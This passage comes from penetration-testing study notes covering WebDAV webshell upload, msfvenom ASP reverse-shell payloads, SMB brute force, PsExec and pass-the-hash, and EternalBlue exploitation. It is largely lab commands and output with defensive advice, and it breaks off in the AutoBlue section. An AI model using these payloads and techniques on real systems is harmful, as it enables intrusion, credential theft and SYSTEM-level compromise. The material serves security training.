 -h, --help              Display this help message.
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `-t` | Open a folder even if it does not advertise WebDAV support |
| `-r <file>` | Read commands from a script file instead of the rc file |
| `-p <proxy>` | Send traffic through an HTTP proxy |
| `-V` | Print the version |
| `-h` | Print help |

Purpose: open an interactive session on the WebDAV collection.

```bash
cadaver http://10.2.17.124/webdav
```

Sample session:

```text
Authentication required for 10.2.17.124 on server '10.2.17.124':
Username: bob
Password:
dav:/webdav/> ls
Listing collection '/webdav/': succeeded.
Coll:   DavTestDir_U3tigmD3SFfZz          0  Dec 24 06:52
        AttackDefense.txt                13  Jan  2  2021
        web.config                      168  Jan  2  2021
dav:/webdav/> put /usr/share/webshells/asp/webshell.asp
Uploading /usr/share/webshells/asp/webshell.asp to
  `/webdav/webshell.asp':
Progress: 100.0% of 1362 bytes  succeeded.
dav:/webdav/>
```

How to read it:

- The `Authentication required` prompt is Basic auth. The password is not
  echoed.
- `ls` shows three entries. `DavTestDir_U3tigmD3SFfZz` is the folder
  davtest created. `AttackDefense.txt` and `web.config` were already
  there, which tells you the share is used by a real application.
- `put` prints the local path, the remote path, and the byte count. The
  `1362 bytes` matches the size of the Kali webshell, so the upload is
  complete.
- The remote path is `/webdav/webshell.asp`, so the URL to request is
  `http://10.2.17.124/webdav/webshell.asp`.

**What the uploaded shell does.** The Kali file
`/usr/share/webshells/asp/webshell.asp` is a small ASP script that takes a
command from the query string and runs it with `wscript.shell`. Requesting
`webshell.asp?cmd=whoami` returns the output of `whoami`. It is a command
execution shell, not a reverse shell, so you drive it with your browser or
curl.

**Useful cadaver commands:**

| Command | Meaning |
|---------|---------|
| `ls` | List the current collection |
| `cd <dir>` | Change collection |
| `put <local>` | Upload a local file |
| `get <remote>` | Download a remote file |
| `mkcol <dir>` | Create a collection (folder) |
| `delete <file>` | Delete a file |
| `move <a> <b>` | Move or rename |
| `copy <a> <b>` | Copy |
| `quit` | Exit |

**Common mistakes and fixes:**

- Uploading to the wrong folder. Fix: `pwd` and `ls` before `put`, and
  note the exact remote path cadaver prints.
- Using a `.txt` name for an ASP payload. Fix: keep the `.asp` extension,
  because IIS decides whether to execute based on the extension.
- Forgetting that the shell needs a command parameter. Fix: request
  `webshell.asp?cmd=whoami`, not just `webshell.asp`.

**Worked example.** You run `cadaver http://10.2.17.124/webdav`, log in as
`bob`, list the folder, and see the davtest directory. You `put` the Kali
ASP webshell, get `100.0% of 1362 bytes succeeded`, then browse to
`http://10.2.17.124/webdav/webshell.asp?cmd=whoami` and see
`nt authority\system` in the page. That is a SYSTEM-level web shell.

**Lab question angle:** "What is the full URL of the uploaded web shell?"
or "What user does the web shell run as?" The URL is the path cadaver
printed. The user comes from running `whoami` through the shell.

**Why it works and how defenders stop it:** WebDAV write access plus IIS
script execution equals code execution as the IIS worker account, which is
often highly privileged. Defenders disable WebDAV, remove write
permissions, block script extensions in upload folders, and run
application pools under a low-privilege identity.

**Memory aid:** cadaver is FTP for WebDAV. Log in, `ls`, `put`, request.

### 3.9 Uploading an ASP Payload: msfvenom, Handler, and the Metasploit Module

**In one line:** You can turn a Meterpreter payload into an ASP file,
upload it through WebDAV, and catch the callback, either by hand or with
the `iis_webdav_upload_asp` module.

**Theory in simple words.** A web shell that runs single commands is
useful, but a Meterpreter session is far more capable: file upload and
download, process migration, credential dumping, pivoting. To get one, you
need a payload file that IIS will execute and that calls back to your
machine. `msfvenom` builds that file. `multi/handler` listens for the
callback.

Analogy: msfvenom writes the letter and puts it in an envelope. WebDAV is
the mail slot. The handler is the phone number written inside, waiting for
the reply call.

**How it works:**

1. Generate an ASP payload with `msfvenom`, pointing `LHOST` at your
   machine and `LPORT` at a free port.
2. Start `multi/handler` with the matching payload, `LHOST`, and `LPORT`.
3. Upload the `.asp` file to the WebDAV folder.
4. Request the file over HTTP.
5. IIS executes it, the payload connects back, and a session opens.

**Hands-on.** Tool: msfvenom, the Metasploit payload generator, plus
`multi/handler`, the generic listener.

Purpose: build the ASP reverse shell.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.2 \
LPORT=1234 -f asp > shell.asp
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-p windows/meterpreter/reverse_tcp` | Meterpreter, Windows, reverse |
| `LHOST=10.10.5.2` | Your IP, the address the target calls |
| `LPORT=1234` | Your listening port |
| `-f asp` | Output format: ASP script |
| `> shell.asp` | Write the payload to a file |

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of asp file: 38685 bytes
```

How to read it: the two `[-]` lines are informational, not errors. They
tell you Metasploit inferred Windows and x86 from the payload name. The
`Final size` is the file you will upload. 38 KB is normal for an ASP
stager.

Purpose: start the listener that will receive the session.

```bash
msfconsole -q
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.5.2
set LPORT 1234
run
```

Part-by-part:

| Command | Meaning |
|---------|---------|
| `use multi/handler` | Generic module that accepts any payload |
| `set payload ...` | Must match the payload inside the ASP file exactly |
| `set LHOST` | Your IP, same value as in msfvenom |
| `set LPORT` | Your port, same value as in msfvenom |
| `run` | Start listening |

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:1234
[*] Sending stage (175174 bytes) to 10.2.30.233
[*] Meterpreter session 1 opened
    (10.10.5.2:1234 -> 10.2.30.233:49752) at 2021-12-24 07:40:56
```

How to read it: `Sending stage` means the target connected and the handler
is now pushing the Meterpreter DLL. `session 1 opened` is the success
line. The arrow shows your listener on the left and the target's ephemeral
source port on the right.

**The Metasploit alternative.** Instead of uploading by hand, Metasploit
has a module that does the whole WebDAV upload for you.

Purpose: find modules that upload files to IIS.

```bash
search iis upload
```

Sample output:

```text
 #  Name                                          Date        Rank
 -  ----                                          ----        ----
 0  exploit/windows/scada/advantech_webaccess_...  2016-02-05  excellent
 1  exploit/windows/iis/iis_webdav_upload_asp      2004-12-31  excellent
 2  exploit/windows/http/umbraco_upload_aspx       2012-06-28  excellent
```

How to read it: entry 1 is the one that matches WebDAV. Entry 0 is a SCADA
product and entry 2 is a CMS, so neither applies to a plain IIS server.

Purpose: upload and execute the ASP payload through WebDAV.

```bash
use exploit/windows/iis/iis_webdav_upload_asp
set HttpUsername bob
set HttpPassword password_123321
set RHOSTS 10.2.30.233
set PATH /webdav/metasploit.asp
exploit
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `HttpUsername` | WebDAV username |
| `HttpPassword` | WebDAV password |
| `RHOSTS` | Target address |
| `PATH` | Remote path and file name for the payload |
| `RPORT` | Target port, default 80 |
| `SSL` | Use HTTPS instead of HTTP |

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Checking /webdav/metasploit.asp
[*] Uploading 611005 bytes to /webdav/metasploit.txt...
[*] Moving /webdav/metasploit.txt to /webdav/metasploit.asp...
[*] Executing /webdav/metasploit.asp...
[*] Deleting /webdav/metasploit.asp (this doesn't always work)...
[*] Sending stage (175174 bytes) to 10.2.30.233
[*] Meterpreter session 2 opened
    (10.10.5.2:4444 -> 10.2.30.233:49776) at 2021-12-24 07:47:42
```

How to read it: the module uploads as `.txt` first, then uses WebDAV
`MOVE` to rename it to `.asp`. That two-step trick defeats servers that
block direct `.asp` uploads but allow `.txt`. `Deleting ... (this doesn't
always work)` is honest: the module tries to clean up and often cannot.

> **TRAP:** The module's `LPORT` defaults to 4444, not the 1234 you used
> in msfvenom. The module generates its own payload, so the port only has
> to match the handler it starts itself. Do not reuse a handler that is
> already listening on 4444.

**Useful variations:**

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.5.2 \
LPORT=443 -f aspx > shell.aspx
```

Use `aspx` when ASP is blocked but ASPX is allowed, and `x64` when the
target is 64-bit. The handler payload must match.

**Common mistakes and fixes:**

- Handler payload does not match the generated payload. Fix: copy the
  exact `-p` string into `set payload`.
- `LHOST` set to `127.0.0.1` or to a NAT address the target cannot reach.
  Fix: use the interface address the target can route to.
- Uploading to a folder without execute permission. Fix: upload to the
  WebDAV root or a folder that already serves `.asp`.

**Worked example.** You generate `shell.asp` with `LHOST=10.10.5.2` and
`LPORT=1234`, start the handler, upload with cadaver, then request
`http://10.2.30.233/webdav/shell.asp`. The handler prints `Sending stage`
and `session 1 opened`. You run `getuid` and see
`NT AUTHORITY\IUSR` or `NT AUTHORITY\SYSTEM` depending on the IIS
configuration.

**Lab question angle:** "What is the full path of the uploaded payload?"
or "Which Metasploit module automates the WebDAV upload?" The answers are
the `PATH` value and `exploit/windows/iis/iis_webdav_upload_asp`.

**Why it works and how defenders stop it:** IIS executes files based on
extension, and WebDAV lets authenticated users write files. Defenders
block script extensions in writable folders, disable WebDAV, and monitor
for `.txt` to `.asp` rename operations.

**Memory aid:** msfvenom builds it, WebDAV carries it, handler catches it.

### 3.10 SMB, Authentication, and PsExec

**In one line:** SMB is Windows file and printer sharing on port 445, it
authenticates with a challenge-response exchange, and PsExec abuses that
authentication to run commands as SYSTEM.

**Theory in simple words.** SMB (Server Message Block) shares files and
peripherals such as printers and serial ports between computers on a local
network. It uses TCP 445. Before that, SMB ran on top of NetBIOS on port
139, and old hosts still show both. SAMBA is the open-source Linux
implementation, which lets Windows clients reach Linux shares.

SMB has two authentication levels:

- **User authentication:** you provide a username and password to reach
  the server at all.
- **Share authentication:** you provide a password to open a specific
  restricted share.

Both use challenge-response, not clear-text passwords on the wire.

**The challenge-response exchange:**

```text
  Client                                          Server
     |                                               |
     |------ Authentication Request ---------------->|
     |                                               |
     |<----- Encrypt string with user's hash --------|
     |                                               |
     |------ Encrypted string ---------------------->|
     |                                               |
     |<----- Access Granted -------------------------|
```

The server sends a random string (the challenge). The client encrypts it
with the hash of the user's password and sends the result. The server does
the same computation with the hash it stores and compares. The password
never crosses the network, but the hash does the authenticating. That is
why a stolen hash is as good as a password, which is the whole basis of
pass-the-hash in block 3.30.

Analogy: the server asks a question it already knows the answer to. If you
can produce the right answer, it does not care whether you learned it by
heart or copied it from someone else's notes.

**PsExec.** PsExec is a lightweight telnet replacement from Microsoft that
runs processes on remote Windows systems using any user's credentials. It
authenticates over SMB. It is similar to RDP, except that instead of a GUI
you send commands through CMD.

How PsExec works under the hood:

1. It connects to SMB with the credentials you supply.
2. It writes a small service executable to the `ADMIN$` share, which maps
   to `C:\Windows`.
3. It creates and starts a Windows service that runs that executable.
4. The service runs as `NT AUTHORITY\SYSTEM`, so your command runs as
   SYSTEM.
5. It removes the service and the file, or tries to.

That is why PsExec is so valuable: any local administrator credential
becomes a SYSTEM shell, because services run as SYSTEM.

**How the exploitation process works (from the notes):**

1. Identify valid user accounts and their passwords or hashes.
2. The most common technique is an SMB login brute-force.
3. Narrow the brute-force to common Windows accounts such as
   `Administrator`.
4. Authenticate with PsExec and run commands or get a reverse shell.

**Worked example.** You scan `10.2.24.221` and see 445 open with
`microsoft-ds?`. You brute-force SMB logins and get four valid pairs. You
try `psexec.py Administrator@10.2.24.221 cmd.exe`, get
`nt authority\system`, and now hold the highest privilege on the host.

**Lab question angle:** "Which protocol does PsExec use for
authentication?" The answer is SMB. "What privilege does a PsExec shell
run as?" The answer is `NT AUTHORITY\SYSTEM`.

**Why it works and how defenders stop it:** SMB must accept remote
authentication, and Windows services must run as SYSTEM. Defenders disable
SMBv1, require SMB signing, remove local administrator reuse across hosts,
enable Windows Defender rules for PsExec-style service creation, and
restrict `ADMIN$` access.

**Memory aid:** SMB authenticates, PsExec creates a service, services run
as SYSTEM.

### 3.11 SMB Brute Force with smb_login

**In one line:** The Metasploit `smb_login` scanner tries a user list
against a password list over SMB and prints every valid pair.

**Theory in simple words.** SMB login attempts are cheap and fast, and
Windows does not lock accounts by default in most lab images. A short user
list of common accounts plus a password list is often enough. The scanner
also tells you which accounts are administrators, because the module reads
the account's group membership from the successful session.

**How it works:**

1. Confirm 445 is open and SMB is answering.
2. Start PostgreSQL and Metasploit, because the scanner stores results in
   the database.
3. Select `auxiliary/scanner/smb/smb_login`.
4. Set the user file, password file, and target.
5. Turn `VERBOSE` off so you only see successes.
6. Run and read the `[+]` lines.

**Hands-on.** Tool: Metasploit `smb_login` auxiliary module.

Purpose: confirm the SMB service and its version.

```bash
nmap -sV -sC 10.2.24.221
```

Sample output (abridged):

```text
Nmap scan report for 10.2.24.221
Host is up (0.0031s latency).
Not shown: 996 closed ports
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-408S766
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   2.02:
|_  Message signing enabled but not required
```

How to read it: `microsoft-ds?` with no version means Nmap could not pull
a product string, which is common on modern SMB. The RDP certificate leaks
the computer name `EC2AMAZ-408S766`. `Message signing enabled but not
required` is the important line: without required signing, relay and
pass-the-hash attacks are easier.

Purpose: start the database and the console.

```bash
service postgresql start && msfconsole
```

Purpose: select the SMB login scanner.

```bash
search smb_login
use auxiliary/scanner/smb/smb_login
```

Sample output:

```text
 #  Name                             Disclosure Date  Rank    Check
 -  ----                             ---------------  ----    -----
 0  auxiliary/scanner/smb/smb_login                   normal  No
```

Purpose: configure and run the brute-force.

```bash
set USER_FILE /usr/share/metasploit-framework/data/wordlists/\
common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/\
unix_passwords.txt
set RHOSTS 10.2.24.221
set VERBOSE false
run
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `USER_FILE` | Usernames to try, one per line |
| `PASS_FILE` | Passwords to try, one per line |
| `RHOSTS` | Target address or range |
| `VERBOSE` | `false` hides failed attempts |
| `STOP_ON_SUCCESS` | Stop after the first valid pair per host |
| `BLANK_PASSWORDS` | Also try an empty password |
| `USER_AS_PASS` | Also try the username as its own password |

Sample output:

```text
[+] 10.2.24.221:445 - Success: '.\sysadmin:samantha'
[+] 10.2.24.221:445 - Success: '.\demo:victoria'
[+] 10.2.24.221:445 - Success: '.\auditor:elizabeth'
[+] 10.2.24.221:445 - Success: '.\administrator:qwertyuiop' Admin
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

How to read it:

- `.\` means the local machine, not a domain. So these are local accounts.
- Each `[+]` line is a valid username and password pair.
- The trailing `Administrator` on the last line is the module telling you
  that account is a local administrator. That is the one you want.
- `Scanned 1 of 1 hosts` confirms the run finished.

**Useful variations:**

```bash
set SMBUser administrator
set STOP_ON_SUCCESS true
set BRUTEFORCE_SPEED 2
```

`SMBUser` pins one account when you already know the username.
`STOP_ON_SUCCESS` saves time. `BRUTEFORCE_SPEED` from 0 to 5 slows the run
down when the target starts dropping connections.

**Common mistakes and fixes:**

- Using the Kali wordlist path
  `/usr/share/wordlists/metasploit/...` inside Metasploit. Fix: Metasploit
  ships its own copy under
  `/usr/share/metasploit-framework/data/wordlists/`.
- Leaving `VERBOSE true` on a large list. Fix: set it to `false` and read
  only the `[+]` lines.
- Assuming a valid credential means administrator. Fix: look for the
  trailing group name, or check with `crackmapexec`.

**Worked example.** You run the scanner against `10.2.24.221` with the
common users list and the Unix passwords list. Four accounts come back.
You pick `administrator:qwertyuiop` because the module flagged it as an
administrator, and move to PsExec.

**Lab question angle:** "What is the password of the Administrator
account?" The answer is the value after the colon on the `[+]` line that
ends with the Administrator group name.

**Why it works and how defenders stop it:** SMB accepts password
authentication from the network, and lab images reuse weak passwords.
Defenders enforce account lockout thresholds, long unique passwords,
multi-factor authentication, and network segmentation.

**Memory aid:** `[+]` means valid, trailing `Administrator` means you win.

### 3.12 PsExec in Practice: psexec.py and the Metasploit Module

**In one line:** Two tools turn a valid SMB credential into a SYSTEM shell:
Impacket's `psexec.py` on the command line, and Metasploit's
`exploit/windows/smb/psexec` module.

**Theory in simple words.** Both tools do the same thing: authenticate
over SMB, drop a service binary, start the service, and give you a shell
running as SYSTEM. `psexec.py` is faster and leaves fewer traces in
Metasploit. The Metasploit module gives you a Meterpreter session, which
is better for post-exploitation.

Analogy: two different delivery companies. One drops a small package and
leaves. The other drops the package and stays to help you unpack it.

**How it works:**

1. You have a valid local administrator credential.
2. The tool connects to `ADMIN$` over SMB.
3. It uploads a service executable with a random name.
4. It creates a service with a random name and starts it.
5. The service runs your command or payload as SYSTEM.
6. It removes the service and file, or tries to.

**Hands-on.** Tool: `psexec.py` from Impacket, pre-installed on Kali.

Purpose: get an interactive SYSTEM command shell.

```bash
psexec.py Administrator@10.2.24.221 cmd.exe
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `Administrator@10.2.24.221` | Username and target in `user@host` form |
| `cmd.exe` | Program to run on the target |
| `-hashes <LM:NT>` | Optional: authenticate with a hash instead of a password |
| `-dc-ip <ip>` | Optional: domain controller address for domain accounts |

Sample output (first attempt, wrong password):

```text
Impacket v0.9.22.dev1+20200929.152157.fe642b24
Password:
[-] SMB SessionError: STATUS_LOGON_FAILURE(The attempted logon is
    invalid. This is either due to a bad username or authentication
    information.)
```

Sample output (second attempt, correct password):

```text
Impacket v0.9.22.dev1+20200929.152157.fe642b24
Password:
[*] Requesting shares on 10.2.24.221.....
[*] Found writable share ADMIN$
[*] Uploading file OhctwHQr.exe
[*] Opening SVCManager on 10.2.24.221.....
[*] Creating service gsFu on 10.2.24.221.....
[*] Starting service gsFu.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system
```

How to read it:

- `STATUS_LOGON_FAILURE` means the password was wrong. It does not mean
  the account is locked or missing.
- `Found writable share ADMIN$` confirms you have administrative access.
  A normal user cannot write there.
- `Uploading file OhctwHQr.exe` is the random service binary.
- `Creating service gsFu` is the random service name.
- `nt authority\system` is the proof. You are now the operating system
  itself, above Administrator.

**The Metasploit version.**

Purpose: get a Meterpreter session over SMB.

```bash
use exploit/windows/smb/psexec
set RHOSTS 10.2.24.221
set SMBUser Administrator
set SMBPass qwertyuiop
exploit
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `RHOSTS` | Target address |
| `SMBUser` | Username |
| `SMBPass` | Password, or `LM:NT` hash pair |
| `SMBDomain` | Domain, or `.` for a local account |
| `target` | Upload method: Native, PowerShell, MOF, Command |

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:4444
[*] 10.2.24.221:445 - Connecting to the server...
[*] 10.2.24.221:445 - Authenticating to 10.2.24.221:445 as user
    'Administrator'...
[*] 10.2.24.221:445 - Selecting PowerShell target
[*] 10.2.24.221:445 - Executing the payload...
[+] 10.2.24.221:445 - Service start timed out, OK if running a command
    or non-service executable...
[*] Sending stage (176195 bytes) to 10.2.24.221
[*] Meterpreter session 1 opened
    (10.10.5.2:4444 -> 10.2.24.221:49705) at 2021-12-25 02:20:04
```

How to read it: `Service start timed out, OK if running a command` is a
`[+]` line, not a failure. The service started and the payload ran, but
the service control manager did not get a clean stop signal. The session
opened immediately after, which confirms it worked.

**Useful variations:**

```bash
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:\
e3c61a68f1b89ee6c8ba9507378dc88d Administrator@10.2.28.132
```

That is pass-the-hash with Impacket. The first value is the LM hash, which
is the constant placeholder `aad3b435b51404eeaad3b435b51404ee` on modern
Windows. The second is the NT hash. Block 3.30 covers the full technique.

**Common mistakes and fixes:**

- Using `.\Administrator` in `SMBUser`. Fix: use `Administrator` and set
  `SMBDomain` to `.` if the module needs it.
- Forgetting that `psexec.py` prompts for the password. Fix: it is
  interactive by design; type it at the prompt.
- Assuming failure from `Service start timed out`. Fix: check whether the
  session opened anyway.

**Worked example.** You have `administrator:qwertyuiop` from the SMB brute
force. You run `psexec.py Administrator@10.2.24.221 cmd.exe`, type the
password, and get `nt authority\system`. You then run `whoami`,
`hostname`, and `ipconfig` to record the host and its network position,
because that is what you need for lateral movement.

**Lab question angle:** "What user does the PsExec shell run as?" The
answer is `nt authority\system`. "Which share does PsExec write to?" The
answer is `ADMIN$`.

**Why it works and how defenders stop it:** PsExec needs administrative
SMB access and the ability to create a service, and services run as
SYSTEM. Defenders restrict local administrator rights, enable SMB signing,
block service creation by non-system accounts, and alert on `ADMIN$`
writes followed by service creation.

**Memory aid:** PsExec equals ADMIN$ plus a service plus SYSTEM.

### 3.13 MS17-010 EternalBlue: What It Is

**In one line:** EternalBlue is an exploit for a bug in Windows SMBv1 that
lets an unauthenticated attacker run code as SYSTEM, and it is the single
most valuable Windows vulnerability in the exam syllabus.

**Theory in simple words.** MS17-010 is Microsoft's bulletin for a set of
bugs in how SMBv1 handles specially crafted packets. The most famous
exploit for it is EternalBlue, which was developed by the NSA and leaked
to the public by the Shadow Brokers group in 2017. The exploit sends
malformed SMBv1 packets that corrupt kernel memory, and from that
corruption it builds arbitrary code execution.

Analogy: SMBv1 is a clerk who accepts any form without checking the box
sizes. EternalBlue hands over a form so long that it overwrites the next
form on the desk, and the clerk then reads the attacker's instructions as
if they were the manager's.

**Why it matters so much:**

- It needs no credentials. You do not need a username, a password, or a
  hash.
- It runs as SYSTEM, the highest privilege on the host.
- It is a single packet exchange, so it is fast.
- It affects a huge range of versions: Windows Vista, 7, Server 2008,
  8.1, Server 2012, 10, and Server 2016.
- Public exploit code exists, so both Metasploit and standalone tools can
  run it.

**How it works:**

1. The attacker connects to port 445 and negotiates SMBv1.
2. The exploit sends a series of crafted SMBv1 requests that cause a
   buffer overflow in the kernel's SMB handling.
3. It grooms the kernel pool so that the overflow lands on a predictable
   structure.
4. It overwrites a function pointer or a similar control structure.
5. It executes a small shellcode stub, which then loads a larger payload.
6. The payload runs as SYSTEM and connects back to the attacker.

**The patch and the timeline.** Microsoft released a patch in March 2017.
Many organisations did not apply it, which is why the exploit stayed
useful for years. The notes say the WannaCry ransomware used EternalBlue
on June 27, 2017. Widely reported coverage places the WannaCry outbreak
on 12 May 2017. Keep the course value for the exam, but flag the conflict
in your notes.

**CVE numbering.** The theory slide names CVE-2017-0144. The Nmap script
output on page 21 names CVE-2017-0143. Both are correct: MS17-010 covers
several related CVEs, CVE-2017-0143 through CVE-2017-0148, and different
tools cite different members of that set. Do not treat the mismatch as an
error.

**How you check for it:**

- Metasploit: `auxiliary/scanner/smb/smb_ms17_010`
- Nmap: `--script smb-vuln-ms17-010`
- Manual: AutoBlue's checker script

**Worked example.** You scan a host and see 445 open with
`Microsoft Windows Server 2008 R2 - 2012 microsoft-ds`. Server 2008 R2 is
on the affected list. You run the Nmap vulnerability script, get
`State: VULNERABLE`, and then choose between the Metasploit module and
AutoBlue.

**Lab question angle:** "Which port and protocol does EternalBlue
target?" The answer is TCP 445, SMBv1. "Does the exploit need
credentials?" No.

**Why it works and how defenders stop it:** SMBv1 has memory-safety bugs
in kernel code that runs before authentication. Defenders disable SMBv1
entirely, apply MS17-010, block 445 at the perimeter, and monitor for the
characteristic SMBv1 exploit traffic.

**Memory aid:** EternalBlue is SMBv1 plus no credentials plus SYSTEM.

### 3.14 EternalBlue with Metasploit

**In one line:** One Metasploit module checks the target and exploits it in
the same run, and it prints a clear `Host is likely VULNERABLE` line
before it starts.

**Theory in simple words.** The module
`exploit/windows/smb/ms17_010_eternalblue` runs the auxiliary checker
first, then performs the pool grooming and the overflow. If the check
fails, it stops. If the check passes, it continues automatically.

**How it works:**

1. Set `RHOSTS` to the target.
2. Set `LHOST` to your address. The module uses a reverse TCP payload.
3. Run `exploit`. The module calls the checker.
4. Read the checker result. `Host is likely VULNERABLE` means continue.
5. The module grooms the kernel pool, sends the exploit, and opens a
   session.

**Hands-on.** Tool: Metasploit `ms17_010_eternalblue` exploit module.

Purpose: exploit the target.

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.12
set LHOST 10.10.10.10
exploit
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `RHOSTS` | Target address |
| `LHOST` | Your address for the reverse connection |
| `LPORT` | Your listening port, default 4444 |
| `RPORT` | Target SMB port, default 445 |
| `ProcessName` | Process to inject into, default `spoolsv.exe` |
| `MaxExploitAttempts` | How many times to retry the grooming |

Sample output (abridged):

```text
[*] Started reverse TCP handler on 10.10.10.10:4444
[*] 10.10.10.12:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.10.10.12:445 - Host is likely VULNERABLE to MS17-010!
    Windows Server 2008 R2 Standard 7601 Service Pack 1 x64 (64-bit)
[*] 10.10.10.12:445 - Scanned 1 of 1 hosts (100% complete)
[+] 10.10.10.12:445 - The target is vulnerable.
[*] 10.10.10.12:445 - Connecting to target for exploitation.
[+] 10.10.10.12:445 - Connection established for exploitation.
[+] 10.10.10.12:445 - Target OS selected valid for OS indicated by SMB
[*] 10.10.10.12:445 - CORE raw buffer dump (51 bytes)
[*] 10.10.10.12:445 - 0x00000000  57 69 6e 64 6f 77 73 20 53 65  Windows
[*] 10.10.10.12:445 - Trying exploit with 12 Groom Allocations.
[*] 10.10.10.12:445 - Sending all but last fragment of exploit packet
[*] 10.10.10.12:445 - Starting non-paged pool grooming
[+] 10.10.10.12:445 - Sending SMBv2 buffers
[+] 10.10.10.12:445 - Closing SMBv1 connection creating free hole
[*] 10.10.10.12:445 - Sending final SMBv2 buffers.
```

The screenshot ends here. The session line is below the frame.

How to read it:

- `Host is likely VULNERABLE` plus the exact build string is the checker
  result. The build `7601 Service Pack 1 x64` tells you the exploit will
  use the x64 path.
- `CORE raw buffer dump` is the module printing the SMB reply bytes. It is
  diagnostic, not an error.
- `12 Groom Allocations` is the number of kernel pool objects it creates
  to make the overflow land predictably.
- `Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer`
  is the core of the technique: free a block of the right size, then
  allocate into it.
- `Sending final SMBv2 buffers` is the last step before the payload runs.

**Useful variations:**

```bash
set target 0
check
```

`check` runs only the vulnerability check without exploiting, which is
useful when you want evidence for a report without risking a crash. The
`target` list varies by module version; `show targets` prints it.

**Common mistakes and fixes:**

- Running it against a patched host. Fix: the checker stops you, but read
  the line rather than assuming the module is broken.
- Running it twice in a row on the same host. Fix: the first attempt can
  leave the SMB service in a bad state, so a second run may fail or crash
  the host. Reboot the target in a lab if needed.
- Forgetting `LHOST`. Fix: the module needs a reachable address for the
  reverse payload.

**Worked example.** You set `RHOSTS 10.10.10.12` and `LHOST 10.10.10.10`,
run `exploit`, and watch the checker confirm
`Windows Server 2008 R2 Standard 7601 Service Pack 1 x64`. The grooming
lines follow, then `Meterpreter session 1 opened`. You run `getuid` and
see `NT AUTHORITY\SYSTEM`.

**Lab question angle:** "What is the exact OS build of the EternalBlue
target?" The answer is in the checker line: `7601 Service Pack 1 x64`.

**Why it works and how defenders stop it:** the module exploits the same
SMBv1 kernel bug as the manual tool. Defenders disable SMBv1 and patch.

**Memory aid:** check, groom, overflow, SYSTEM.

### 3.15 Manual EternalBlue with AutoBlue

**In line:** AutoBlue is a standalone Python toolkit that checks and
exploits MS17-010 without Metasploit, which matters when Metasploit is
unavailable or when you want to see the exploit mechanics.

**Theory in simple words.** Metasploit hides the exploit inside a module.
AutoBlue exposes it as scripts you run yourself: a checker, a shellcode
generator, and an exploit sender. The notes use it against a Windows
Server 2008 R2 VM at `10.10.10.12` from a Kali host at `10.10.10.10`.

**How it works:**

1. Clone the AutoBlue repository.
2. Scan the target to confirm 445 is open and identify the version.
3. Run the Nmap vulnerability script or AutoBlue's checker.
4. Generate the shellcode with the matching `msfvenom` command.
5. Run the exploit script with the target address and the shellcode.
6. Catch the shell with a listener.

**Hands-on.** Tool: AutoBlue-MS17-010, from
`https://github.com/3ndG4me/AutoBlue-MS17-010`.

Purpose: confirm the target and its OS.

```bash
sudo nmap -sV -p 445 -O 10.10.10.12
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-sV` | Version detection |
| `-p 445` | Only the SMB port |
| `-O` | OS fingerprinting |
| `10.10.10.12` | Target address |

Sample output:

```text
PORT    STATE SERVICE      VERSION
445/tcp open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012
MAC Address: 08:00:27:CE:9D:1A (Oracle VirtualBox virtual NIC)

Warning: OSScan results may be unreliable because we could not find
at least 1 open and 1 closed port
Device type: general purpose
Running: Microsoft Windows 7|2008|8.1
OS details: Microsoft Windows 7 SP0 - SP1, Windows Server 2008 SP1,
Windows Server 2008 R2, Windows 8, or Windows 8.1 Update 1
Service Info: OS: Windows Server 2008 R2 - 2012
```

How to read it: the service banner is more specific than the OS
fingerprint. `Microsoft Windows Server 2008 R2 - 2012` is the SMB string.
The `Warning: OSScan results may be unreliable` line appears because only
one port is open, so Nmap has nothing to compare. Trust the service
banner.

Purpose: check for MS17-010 with Nmap.

```bash
nmap -p 445 --script smb-vuln-ms17-010 10.10.10.12
```

The command line is not visible in the screenshot, which starts at the
`Starting Nmap` line. This is the reconstruction that produces the shown
output. Verify against your own run.

Sample output:

```text
PORT    STATE SERVICE      VERSION
445/tcp open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012

Host script results:
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|     Disclosure date: 2017-03-14
|     References:
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
```

How to read it: `State: VULNERABLE` is the answer. `CVE-2017-0143` is one
member of the MS17-010 set. `Risk factor: HIGH` and the disclosure date
are useful for the report.

**ADDED CONTEXT:** the screenshots do not show the AutoBlue commands
